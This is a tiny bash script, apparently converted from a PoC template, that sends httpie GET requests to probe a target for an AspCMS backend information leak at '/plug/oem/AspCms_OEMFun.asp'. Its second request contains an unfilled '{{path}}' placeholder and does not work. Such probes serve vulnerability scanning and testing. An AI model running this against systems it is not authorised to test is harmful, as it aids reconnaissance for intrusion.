#!/bin/bash
# Converted from pocs\aspcms-backend-leak.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/plug/oem/AspCms_OEMFun.asp"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/{{path}}"
